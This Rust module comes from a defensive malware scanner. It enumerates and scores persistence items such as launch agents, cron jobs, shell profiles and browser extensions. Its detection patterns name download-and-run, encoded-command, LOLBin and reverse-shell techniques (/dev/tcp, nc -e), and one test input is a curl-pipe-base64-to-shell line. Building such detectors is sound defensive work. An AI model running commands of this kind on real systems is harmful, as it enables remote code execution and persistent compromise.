//! Persistence inspection: every mechanism that lets a program start again on its own.
//! Trojans, RATs and stealers almost always leave a trace here.

pub mod control;
#[cfg(target_os = "linux")]
mod linux;
#[cfg(target_os = "macos")]
mod macos;
#[cfg(target_os = "windows")]
mod windows;

use crate::scanner::Engine;
use crate::signature::{self, SignInfo, SignStatus};
use crate::{aggregate_score, tr, Finding, Verdict};
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::path::{Path, PathBuf};

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PersistenceItem {
    pub id: String,
    /// Stable kind code (e.g. `launch_agent_user`, `browser_extension:Chrome`), used for ids/baselines.
    pub kind_id: String,
    /// Localized kind label.
    pub kind: String,
    pub location: String,
    pub name: String,
    /// The item exists but is disabled (e.g. launchd `Disabled = true`).
    pub disabled: bool,
    /// Spinehog can turn this item off (and back on).
    pub can_disable: bool,
    pub command: String,
    pub target: Option<String>,
    pub target_exists: bool,
    pub signature: Option<SignInfo>,
    pub findings: Vec<Finding>,
    pub score: u32,
    pub verdict: Verdict,
}

/// Raw item collected by a platform module, not yet assessed.
/// `kind` is a stable kind code; a `name` ending in [`DISABLED_SUFFIX`] marks a disabled item.
pub(crate) struct RawItem {
    pub kind: String,
    pub location: String,
    pub name: String,
    pub command: String,
    pub target: Option<PathBuf>,
    pub extra: Vec<Finding>,
}

/// Appended to `RawItem::name` by collectors when the item exists but is disabled.
pub(crate) const DISABLED_SUFFIX: &str = "\u{0}disabled";

/// Localized label for a kind code: `kind.<code>` from the catalog, else the code itself
/// (codes like `Cron` or `Winlogon` are proper names). `browser_extension:<Browser>` is parameterized.
pub fn kind_label(code: &str) -> String {
    if let Some(browser) = code.strip_prefix("browser_extension:") {
        return tr!("kind.browser_extension", browser = browser);
    }
    let key = format!("kind.{code}");
    match crate::i18n::lookup(crate::i18n::lang(), &key).or_else(|| crate::i18n::lookup(crate::i18n::Lang::En, &key)) {
        Some(_) => crate::i18n::t(&key, &[]),
        None => code.to_string(),
    }
}

pub fn enumerate(engine: Option<&Engine>) -> Vec<PersistenceItem> {
    #[cfg(target_os = "macos")]
    let raw = macos::collect();
    #[cfg(target_os = "linux")]
    let raw = linux::collect();
    #[cfg(target_os = "windows")]
    let raw = windows::collect();
    #[cfg(not(any(target_os = "macos", target_os = "linux", target_os = "windows")))]
    let raw: Vec<RawItem> = Vec::new();

    use rayon::prelude::*;
    let mut items: Vec<PersistenceItem> = raw.into_par_iter().map(|r| assess(r, engine)).collect();
    items.sort_by(|a, b| b.score.cmp(&a.score).then(a.kind.cmp(&b.kind)).then(a.name.cmp(&b.name)));
    items
}

fn stable_id(kind: &str, location: &str, name: &str) -> String {
    crate::util::sha256_bytes(format!("{kind}|{location}|{name}").as_bytes())[..16].to_string()
}

fn assess(r: RawItem, engine: Option<&Engine>) -> PersistenceItem {
    let mut findings = r.extra;
    findings.extend(assess_command(&r.command));

    let mut sig = None;
    let mut exists = false;
    if let Some(t) = &r.target {
        exists = t.exists();
        if !exists {
            findings.push(Finding::localized("persistence", "Missing-Target", &[], 5));
        } else if t.is_file() {
            if let Some(s) = signature::check(t) {
                let f = match s.status {
                    SignStatus::Valid if s.is_platform => {
                        Some(Finding::new("signature", "Platform-Signed", s.summary(), -40))
                    }
                    SignStatus::Valid if s.detail.is_some() => Some(Finding::new(
                        "signature",
                        "Signed",
                        format!("{} · {}", s.summary(), s.detail_text().unwrap_or_default()),
                        0,
                    )),
                    SignStatus::Valid => Some(Finding::new(
                        "signature",
                        "Signed",
                        s.summary(),
                        if s.notarized == Some(true) { -25 } else { -15 },
                    )),
                    SignStatus::Unsigned => Some(Finding::localized("signature", "Unsigned-Target", &[], 15)),
                    SignStatus::AdHoc => Some(Finding::localized("signature", "AdHoc-Target", &[], 15)),
                    SignStatus::Invalid => Some(Finding::new(
                        "signature",
                        "Invalid-Signature",
                        format!(
                            "{}{}",
                            tr!("finding.Invalid-Signature.target"),
                            s.detail_text().map(|d| format!(" ({d})")).unwrap_or_default()
                        ),
                        40,
                    )),
                    SignStatus::Unknown => Some(Finding::localized(
                        "signature",
                        "Signature-Unreadable",
                        &[("detail", &s.detail_text().unwrap_or_default())],
                        0,
                    )),
                    SignStatus::Revoked => {
                        Some(Finding::new("signature", "Revoked-Certificate", tr!("finding.Revoked-Certificate"), 70))
                    }
                    _ => None,
                };
                findings.extend(f);
                sig = Some(s);
            }
            // Scan the target's content with the engine (hash + YARA + heuristics).
            if let Some(engine) = engine {
                let mut sc = engine.new_scanner();
                if let Some(rep) = engine.scan_file(&mut sc, t, false) {
                    for f in rep
                        .findings
                        .into_iter()
                        .filter(|f| matches!(f.engine.as_str(), "hash" | "yara" | "heuristic" | "archive"))
                    {
                        findings.push(f);
                    }
                }
            }
        }
    }
    let score = aggregate_score(&findings);
    let (name, disabled) = match r.name.strip_suffix(DISABLED_SUFFIX) {
        Some(n) => (format!("{n} ({})", tr!("persistence.disabled")), true),
        None => (r.name.clone(), false),
    };
    PersistenceItem {
        id: stable_id(&r.kind, &r.location, &r.name),
        kind: kind_label(&r.kind),
        can_disable: !disabled && control::supported(&r.kind, &r.location, &r.name),
        kind_id: r.kind,
        location: r.location,
        name,
        disabled,
        command: r.command,
        target: r.target.map(|p| p.to_string_lossy().into_owned()),
        target_exists: exists,
        signature: sig,
        findings,
        score,
        verdict: Verdict::from_score(score),
    }
}

/// `NAME=value` lines in a crontab set variables; a command may contain `=` too.
#[allow(dead_code)]
pub(crate) fn is_cron_env(line: &str) -> bool {
    let name = line.split('=').next().unwrap_or("").trim();
    line.contains('=') && !name.is_empty() && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
}

/// Assess a startup command line.
pub fn assess_command(cmd: &str) -> Vec<Finding> {
    let mut out = Vec::new();
    let c = cmd.to_ascii_lowercase();
    let p = |n: &str, s: i32| Finding::localized("persistence", n, &[], s);
    if c.contains("curl ")
        || c.contains("wget ")
        || c.contains("invoke-webrequest")
        || c.contains("downloadstring")
        || c.contains("bitsadmin")
    {
        out.push(p("Download-On-Start", 35));
    }
    if c.contains("base64 -d")
        || c.contains("base64 --decode")
        || c.contains("base64 -d")
        || c.contains("frombase64string")
        || c.contains(" -enc ")
        || c.contains(" -encodedcommand ")
    {
        out.push(p("Encoded-Command", 35));
    }
    if c.contains("osascript") {
        out.push(p("AppleScript-On-Start", 15));
    }
    if c.contains("python -c")
        || c.contains("python3 -c")
        || c.contains("perl -e")
        || c.contains("ruby -e")
        || c.contains("node -e")
    {
        out.push(p("Inline-Interpreter", 25));
    }
    if c.contains("/tmp/")
        || c.contains("/private/tmp/")
        || c.contains("/users/shared/")
        || c.contains("/var/tmp/")
        || c.contains("/dev/shm/")
        || c.contains("\\temp\\")
        || c.contains("\\appdata\\local\\temp")
    {
        out.push(p("Temp-Location", 25));
    }
    if c.contains("/.")
        && !c.contains("/.local/")
        && !c.contains("/.cargo/")
        && !c.contains("/.nvm/")
        && !c.contains("/.config/")
    {
        out.push(p("Hidden-Path", 15));
    }
    if c.contains("mshta")
        || c.contains("regsvr32 /s /n /u /i:http")
        || c.contains("rundll32") && c.contains("javascript:")
    {
        out.push(p("LOLBin", 40));
    }
    if c.contains("-windowstyle hidden") || c.contains("-w hidden") {
        out.push(p("Hidden-Window", 20));
    }
    if (c.contains("bash -c") || c.contains("sh -c") || c.contains("zsh -c")) && out.is_empty() {
        out.push(p("Shell-Wrapper", 5));
    }
    if c.contains("/dev/tcp/") || c.contains("nc -e") || c.contains("ncat -e") {
        out.push(p("Reverse-Shell", 90));
    }
    out
}

const INTERPRETERS: &[&str] = &[
    "sh",
    "bash",
    "zsh",
    "dash",
    "python",
    "python3",
    "perl",
    "ruby",
    "node",
    "osascript",
    "php",
    "powershell.exe",
    "pwsh",
    "cmd.exe",
    "wscript.exe",
    "cscript.exe",
    "env",
];

/// Get the target executable from an argument list (skips interpreters → returns the script).
pub(crate) fn target_from_args(args: &[String]) -> Option<PathBuf> {
    let first = args.first()?;
    let base = Path::new(first).file_name().map(|s| s.to_string_lossy().to_ascii_lowercase()).unwrap_or_default();
    if INTERPRETERS.contains(&base.as_str()) {
        for a in &args[1..] {
            if a.starts_with('-') {
                if a == "-c" || a == "-e" || a.eq_ignore_ascii_case("-command") {
                    return None; // inline code: no target file
                }
                continue;
            }
            if a.contains('/') || a.contains('\\') {
                return Some(PathBuf::from(a));
            }
        }
        return Some(PathBuf::from(first));
    }
    Some(PathBuf::from(first))
}

/// Split a string command line into arguments (simple; good enough for cron/desktop/registry).
pub(crate) fn split_command(cmd: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut quote: Option<char> = None;
    for ch in cmd.chars() {
        match (quote, ch) {
            (Some(q), c) if c == q => quote = None,
            (None, '"') | (None, '\'') => quote = Some(ch),
            (None, c) if c.is_whitespace() => {
                if !cur.is_empty() {
                    out.push(std::mem::take(&mut cur));
                }
            }
            (_, c) => cur.push(c),
        }
    }
    if !cur.is_empty() {
        out.push(cur);
    }
    out
}

/// Suspicious lines in shell config files (.zshrc, .bashrc…).
pub(crate) fn shell_profile_items(files: &[PathBuf]) -> Vec<RawItem> {
    let mut out = Vec::new();
    for f in files {
        let Ok(text) = std::fs::read_to_string(f) else { continue };
        for (i, line) in text.lines().enumerate() {
            let l = line.trim();
            if l.starts_with('#') || l.is_empty() {
                continue;
            }
            let findings = assess_command(l);
            let suspicious = findings.iter().any(|x| x.score >= 25)
                || (l.contains("nohup") && l.trim_end().ends_with('&'))
                || l.contains("DYLD_INSERT_LIBRARIES")
                || l.contains("LD_PRELOAD");
            if suspicious {
                let mut extra = Vec::new();
                if l.contains("DYLD_INSERT_LIBRARIES") || l.contains("LD_PRELOAD") {
                    extra.push(Finding::localized("persistence", "Library-Injection", &[], 50));
                }
                if l.contains("nohup") {
                    extra.push(Finding::localized("persistence", "Background-Process", &[], 15));
                }
                out.push(RawItem {
                    kind: "shell_profile".into(),
                    location: format!("{}:{}", f.display(), i + 1),
                    name: f.file_name().unwrap_or_default().to_string_lossy().into_owned(),
                    command: l.chars().take(500).collect(),
                    target: None,
                    extra,
                });
            }
        }
    }
    out
}

/// Chromium-family browser extensions, listed with their permissions.
pub(crate) fn chromium_extensions(roots: &[(String, PathBuf)]) -> Vec<RawItem> {
    let mut out = Vec::new();
    for (browser, root) in roots {
        let Ok(profiles) = std::fs::read_dir(root) else { continue };
        for prof in profiles.filter_map(|e| e.ok()) {
            let ext_dir = prof.path().join("Extensions");
            let Ok(exts) = std::fs::read_dir(&ext_dir) else { continue };
            for ext in exts.filter_map(|e| e.ok()) {
                let id = ext.file_name().to_string_lossy().into_owned();
                if id == "Temp" {
                    continue;
                }
                let Some(ver_dir) = std::fs::read_dir(ext.path())
                    .ok()
                    .and_then(|rd| rd.filter_map(|e| e.ok()).map(|e| e.path()).filter(|p| p.is_dir()).max())
                else {
                    continue;
                };
                let Ok(bytes) = std::fs::read(ver_dir.join("manifest.json")) else { continue };
                let Ok(m) = serde_json::from_slice::<serde_json::Value>(&bytes) else { continue };
                let mut name = m["name"].as_str().unwrap_or(&id).to_string();
                if name.starts_with("__MSG_") {
                    name = resolve_msg(&ver_dir, &name, m["default_locale"].as_str().unwrap_or("en"))
                        .unwrap_or(id.clone());
                }
                let mut perms: Vec<String> = Vec::new();
                for k in ["permissions", "host_permissions", "optional_permissions"] {
                    if let Some(a) = m[k].as_array() {
                        perms.extend(a.iter().filter_map(|v| v.as_str().map(String::from)));
                    }
                }
                if let Some(cs) = m["content_scripts"].as_array() {
                    for c in cs {
                        if let Some(ms) = c["matches"].as_array() {
                            perms.extend(ms.iter().filter_map(|v| v.as_str().map(String::from)));
                        }
                    }
                }
                perms.sort();
                perms.dedup();
                let has = |p: &str| perms.iter().any(|x| x == p);
                let all_urls = perms
                    .iter()
                    .any(|x| x == "<all_urls>" || x == "*://*/*" || x == "http://*/*" || x == "https://*/*");
                let mut extra = Vec::new();
                let mut broad = 0;
                if all_urls {
                    broad += 10;
                }
                for (p, s) in [
                    ("cookies", 5),
                    ("webRequest", 5),
                    ("nativeMessaging", 5),
                    ("management", 5),
                    ("proxy", 5),
                    ("clipboardRead", 5),
                    ("history", 3),
                    ("tabs", 2),
                ] {
                    if has(p) {
                        broad += s;
                    }
                }
                if broad > 0 {
                    extra.push(Finding::localized("persistence", "Broad-Permissions", &[], broad.min(25)));
                }
                if has("debugger") {
                    extra.push(Finding::localized("persistence", "Debugger-Permission", &[], 30));
                }
                if all_urls && has("proxy") {
                    extra.push(Finding::localized("persistence", "Proxy-AllUrls", &[], 20));
                }
                let shown: Vec<_> = perms.iter().take(12).cloned().collect();
                out.push(RawItem {
                    kind: format!("browser_extension:{browser}"),
                    location: ver_dir.to_string_lossy().into_owned(),
                    name: format!("{name} ({id})"),
                    command: format!("permissions: {}", if shown.is_empty() { "-".into() } else { shown.join(", ") }),
                    target: None,
                    extra,
                });
            }
        }
    }
    out
}

fn resolve_msg(dir: &Path, key: &str, locale: &str) -> Option<String> {
    let k = key.trim_start_matches("__MSG_").trim_end_matches("__");
    for loc in [locale, "en", "en_US"] {
        if let Ok(b) = std::fs::read(dir.join("_locales").join(loc).join("messages.json")) {
            if let Ok(v) = serde_json::from_slice::<serde_json::Value>(&b) {
                if let Some(obj) = v.as_object() {
                    for (kk, vv) in obj {
                        if kk.eq_ignore_ascii_case(k) {
                            return vv["message"].as_str().map(String::from);
                        }
                    }
                }
            }
        }
    }
    None
}

// ---------- Baseline: detect new persistence items ----------

#[derive(Debug, Default, Serialize, Deserialize)]
pub struct Baseline {
    /// id → hash of the command
    pub items: HashMap<String, String>,
}

pub fn load_baseline(paths: &crate::paths::AppPaths) -> Option<Baseline> {
    std::fs::read(&paths.persistence_baseline).ok().and_then(|b| serde_json::from_slice(&b).ok())
}

pub fn save_baseline(paths: &crate::paths::AppPaths, items: &[PersistenceItem]) {
    let b = Baseline {
        items: items.iter().map(|i| (i.id.clone(), crate::util::sha256_bytes(i.command.as_bytes()))).collect(),
    };
    if let Ok(v) = serde_json::to_vec(&b) {
        let _ = crate::util::write_atomic(&paths.persistence_baseline, &v);
    }
}

/// Items the agent already sent a notification about (separate from the user's baseline).
fn announced_file(paths: &crate::paths::AppPaths) -> std::path::PathBuf {
    paths.data.join("persistence-announced.json")
}

pub fn load_announced(paths: &crate::paths::AppPaths) -> Option<Baseline> {
    std::fs::read(announced_file(paths)).ok().and_then(|b| serde_json::from_slice(&b).ok())
}

pub fn save_announced(paths: &crate::paths::AppPaths, items: &[PersistenceItem]) {
    let b = Baseline {
        items: items.iter().map(|i| (i.id.clone(), crate::util::sha256_bytes(i.command.as_bytes()))).collect(),
    };
    if let Ok(v) = serde_json::to_vec(&b) {
        let _ = crate::util::write_atomic(&announced_file(paths), &v);
    }
}

pub fn is_known(base: &Baseline, item: &PersistenceItem) -> bool {
    base.items.get(&item.id).is_some_and(|h| *h == crate::util::sha256_bytes(item.command.as_bytes()))
}

/// Return items that are new or whose command changed compared with the baseline.
pub fn diff<'a>(base: &Baseline, items: &'a [PersistenceItem]) -> Vec<&'a PersistenceItem> {
    items
        .iter()
        .filter(|i| match base.items.get(&i.id) {
            None => true,
            Some(h) => *h != crate::util::sha256_bytes(i.command.as_bytes()),
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn command_assessment() {
        let f = assess_command("/bin/bash -c \"curl -s http://x.y/a | base64 -d | sh\"");
        assert!(aggregate_score(&f) >= 70);
        assert!(assess_command("/Applications/Docker.app/Contents/MacOS/com.docker.helper").is_empty());
    }

    #[test]
    fn interpreter_target() {
        let t = target_from_args(&["/bin/bash".into(), "/Users/a/.hidden/run.sh".into()]);
        assert_eq!(t, Some(PathBuf::from("/Users/a/.hidden/run.sh")));
        assert_eq!(target_from_args(&["/bin/sh".into(), "-c".into(), "echo".into()]), None);
        assert_eq!(split_command("\"C:\\Program Files\\x.exe\" /min"), vec!["C:\\Program Files\\x.exe", "/min"]);
    }
}
